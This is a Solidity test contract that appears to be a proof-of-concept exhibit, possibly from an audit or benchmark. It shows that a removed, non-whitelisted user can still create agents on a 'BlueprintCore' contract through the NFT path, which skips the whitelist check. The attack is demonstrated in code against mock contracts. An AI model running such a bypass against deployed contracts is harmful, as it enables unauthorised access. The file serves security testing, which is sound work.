// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L11_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // admin whitelists attacker, then removes them (admin intends to block agent creation)
        blueprint.addWhitelistAddress(attacker);
        blueprint.deleteWhitelistAddress(attacker);

        // whitelist-gated path now correctly blocked
        bytes memory gated = abi.encodeCall(
            BlueprintCore.createAgentWithWhitelistUsers,
            (projectId, "prop", address(0), "https://s", uint256(1))
        );
        vm.prank(attacker);
        (bool okGated,) = address(blueprint).call(gated);
        assertFalse(okGated, "whitelist gate unexpectedly passed");

        // attacker mints themselves an NFT (NFT ownership is the documented alternative path)
        nft.mint(attacker, 1);

        // NFT path: no whitelist check at all -> bypass
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (projectId, "prop", address(0), "https://s", uint256(1))
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: createAgentWithNFT reverted for non-whitelisted user");

        // assert agent creation actually happened
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no agent created");
    }
}
